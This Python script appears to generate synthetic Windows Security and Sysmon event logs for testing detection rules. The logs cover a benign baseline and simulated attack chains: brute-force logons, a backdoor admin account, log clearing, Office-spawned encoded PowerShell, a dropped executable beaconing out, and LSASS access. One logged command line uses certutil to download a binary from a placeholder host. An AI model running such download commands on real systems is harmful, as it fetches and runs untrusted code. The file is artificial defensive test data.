"""Generate realistic benign and multi-stage Windows Event XML logs for testing."""

from __future__ import annotations

from html import escape
from pathlib import Path


SAMPLES_DIR = Path(__file__).resolve().parent / "samples"


def _build_event_xml(
    event_id: int,
    channel: str,
    timestamp: str,
    computer: str,
    record_id: int,
    data: dict[str, str],
) -> str:
    """Build a standard Windows Event XML <Event> element."""
    data_nodes = "\n".join(
        f'      <Data Name="{escape(k)}">{escape(v)}</Data>'
        for k, v in data.items()
    )
    return (
        '  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">\n'
        "    <System>\n"
        f"      <EventID>{event_id}</EventID>\n"
        f'      <TimeCreated SystemTime="{escape(timestamp)}"/>\n'
        f"      <EventRecordID>{record_id}</EventRecordID>\n"
        f"      <Channel>{escape(channel)}</Channel>\n"
        f"      <Computer>{escape(computer)}</Computer>\n"
        "    </System>\n"
        "    <EventData>\n"
        f"{data_nodes}\n"
        "    </EventData>\n"
        "  </Event>"
    )


def generate_samples(output_dir: Path | None = None) -> dict[str, Path]:
    """Write synthetic benign and attack-chain XML logs to output_dir."""
    target_dir = output_dir or SAMPLES_DIR
    target_dir.mkdir(parents=True, exist_ok=True)

    # 1. Benign baseline events (should produce zero detections).
    benign_events = [
        _build_event_xml(
            event_id=1,
            channel="Microsoft-Windows-Sysmon/Operational",
            timestamp="2026-12-01T08:00:00.1234567Z",
            computer="WS-CORP-01.corp.local",
            record_id=100,
            data={
                "Image": "C:\\Windows\\System32\\svchost.exe",
                "ParentImage": "C:\\Windows\\System32\\services.exe",
                "CommandLine": "C:\\Windows\\System32\\svchost.exe -k netsvcs",
                "User": "NT AUTHORITY\\SYSTEM",
            },
        ),
        _build_event_xml(
            event_id=3,
            channel="Microsoft-Windows-Sysmon/Operational",
            timestamp="2026-12-01T08:01:00Z",
            computer="WS-CORP-01.corp.local",
            record_id=101,
            data={
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "User": "CORP\\jdoe",
                "SourceIp": "10.10.1.25",
                "DestinationIp": "192.168.10.5",
                "DestinationPort": "443",
            },
        ),
        _build_event_xml(
            event_id=10,
            channel="Microsoft-Windows-Sysmon/Operational",
            timestamp="2026-12-01T08:02:00Z",
            computer="WS-CORP-01.corp.local",
            record_id=102,
            data={
                "SourceImage": "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\MsMpEng.exe",
                "TargetImage": "C:\\Windows\\System32\\lsass.exe",
                "GrantedAccess": "0x1010",
            },
        ),
        _build_event_xml(
            event_id=4688,
            channel="Security",
            timestamp="2026-12-01T08:03:00Z",
            computer="WS-CORP-01.corp.local",
            record_id=103,
            data={
                "NewProcessName": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "ParentProcessName": "C:\\Windows\\explorer.exe",
                "CommandLine": "powershell.exe -EncodedCommand winget-benign-test-chocolatey",
                "SubjectUserName": "jdoe",
                "SubjectDomainName": "CORP",
            },
        ),
    ]
    benign_path = target_dir / "benign_events.xml"
    benign_path.write_text(
        "<Events>\n" + "\n".join(benign_events) + "\n</Events>\n",
        encoding="utf-8",
    )

    # 2. Security log: brute-force 4625 -> 4624, account creation 4720 -> 4732, log clear 1102.
    security_events = []
    rec = 200
    for minute in range(5):
        security_events.append(
            _build_event_xml(
                event_id=4625,
                channel="Security",
                timestamp=f"2026-12-01T09:0{minute}:10Z",
                computer="DC-01.corp.local",
                record_id=rec,
                data={
                    "TargetUserName": "svc_backup",
                    "IpAddress": "185.220.101.42",
                    "LogonType": "10",
                    "Status": "0xC000006D",
                },
            )
        )
        rec += 1

    security_events.append(
        _build_event_xml(
            event_id=4624,
            channel="Security",
            timestamp="2026-12-01T09:06:00Z",
            computer="DC-01.corp.local",
            record_id=rec,
            data={
                "TargetUserName": "svc_backup",
                "IpAddress": "185.220.101.42",
                "LogonType": "10",
            },
        )
    )
    rec += 1

    security_events.append(
        _build_event_xml(
            event_id=4720,
            channel="Security",
            timestamp="2026-12-01T09:08:00Z",
            computer="DC-01.corp.local",
            record_id=rec,
            data={
                "SubjectUserName": "svc_backup",
                "SubjectDomainName": "CORP",
                "TargetUserName": "audit_temp",
            },
        )
    )
    rec += 1

    security_events.append(
        _build_event_xml(
            event_id=4732,
            channel="Security",
            timestamp="2026-12-01T09:09:00Z",
            computer="DC-01.corp.local",
            record_id=rec,
            data={
                "SubjectUserName": "svc_backup",
                "SubjectDomainName": "CORP",
                "TargetUserName": "Administrators",
                "MemberName": "CN=audit_temp,CN=Users,DC=corp,DC=local",
            },
        )
    )
    rec += 1

    security_events.append(
        _build_event_xml(
            event_id=1102,
            channel="Security",
            timestamp="2026-12-01T09:20:00Z",
            computer="DC-01.corp.local",
            record_id=rec,
            data={
                "SubjectUserName": "audit_temp",
                "SubjectDomainName": "CORP",
            },
        )
    )

    security_path = target_dir / "security_attack.xml"
    security_path.write_text(
        "<Events>\n" + "\n".join(security_events) + "\n</Events>\n",
        encoding="utf-8",
    )

    # 3. Sysmon log: Office child process, encoded PS, LOLBin, Dropper -> Exec -> C2, LSASS access.
    sysmon_events = [
        _build_event_xml(
            event_id=1,
            channel="Microsoft-Windows-Sysmon/Operational",
            timestamp="2026-12-01T09:10:00Z",
            computer="WS-CORP-02.corp.local",
            record_id=301,
            data={
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
                "CommandLine": "powershell.exe -EncodedCommand VABlAHMAdAA=",
                "User": "CORP\\asmith",
            },
        ),
        _build_event_xml(
            event_id=1,
            channel="Microsoft-Windows-Sysmon/Operational",
            timestamp="2026-12-01T09:11:00Z",
            computer="WS-CORP-02.corp.local",
            record_id=302,
            data={
                "Image": "C:\\Windows\\System32\\certutil.exe",
                "ParentImage": "C:\\Windows\\System32\\cmd.exe",
                "CommandLine": "certutil.exe -urlcache -f http://example.invalid/sample.bin C:\\Users\\Public\\sample.exe",
                "User": "CORP\\asmith",
            },
        ),
        _build_event_xml(
            event_id=11,
            channel="Microsoft-Windows-Sysmon/Operational",
            timestamp="2026-12-01T09:11:30Z",
            computer="WS-CORP-02.corp.local",
            record_id=303,
            data={
                "Image": "C:\\Windows\\System32\\certutil.exe",
                "TargetFilename": "C:\\Users\\asmith\\AppData\\Local\\Temp\\runner.exe",
                "User": "CORP\\asmith",
            },
        ),
        _build_event_xml(
            event_id=1,
            channel="Microsoft-Windows-Sysmon/Operational",
            timestamp="2026-12-01T09:12:00Z",
            computer="WS-CORP-02.corp.local",
            record_id=304,
            data={
                "Image": "C:\\Users\\asmith\\AppData\\Local\\Temp\\runner.exe",
                "ParentImage": "C:\\Windows\\System32\\cmd.exe",
                "CommandLine": "C:\\Users\\asmith\\AppData\\Local\\Temp\\runner.exe --check",
                "ProcessGuid": "{11111111-2222-3333-4444-555555555555}",
                "User": "CORP\\asmith",
            },
        ),
        _build_event_xml(
            event_id=3,
            channel="Microsoft-Windows-Sysmon/Operational",
            timestamp="2026-12-01T09:12:15Z",
            computer="WS-CORP-02.corp.local",
            record_id=305,
            data={
                "Image": "C:\\Users\\asmith\\AppData\\Local\\Temp\\runner.exe",
                "ProcessGuid": "{11111111-2222-3333-4444-555555555555}",
                "SourceIp": "10.10.2.40",
                "DestinationIp": "185.220.101.42",
                "DestinationPort": "443",
                "User": "CORP\\asmith",
            },
        ),
        _build_event_xml(
            event_id=3,
            channel="Microsoft-Windows-Sysmon/Operational",
            timestamp="2026-12-01T09:13:00Z",
            computer="WS-CORP-02.corp.local",
            record_id=306,
            data={
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "SourceIp": "10.10.2.40",
                "DestinationIp": "93.184.216.34",
                "DestinationPort": "8443",
                "User": "CORP\\asmith",
            },
        ),
        _build_event_xml(
            event_id=10,
            channel="Microsoft-Windows-Sysmon/Operational",
            timestamp="2026-12-01T09:14:00Z",
            computer="WS-CORP-02.corp.local",
            record_id=307,
            data={
                "SourceImage": "C:\\Users\\Public\\audit_tool.exe",
                "TargetImage": "C:\\Windows\\System32\\lsass.exe",
                "GrantedAccess": "0x1010",
            },
        ),
    ]
    sysmon_path = target_dir / "sysmon_attack.xml"
    sysmon_path.write_text(
        "<Events>\n" + "\n".join(sysmon_events) + "\n</Events>\n",
        encoding="utf-8",
    )

    return {
        "benign": benign_path,
        "security": security_path,
        "sysmon": sysmon_path,
    }


if __name__ == "__main__":
    paths = generate_samples()
    for name, path in paths.items():
        print(f"Generated {name}: {path}")
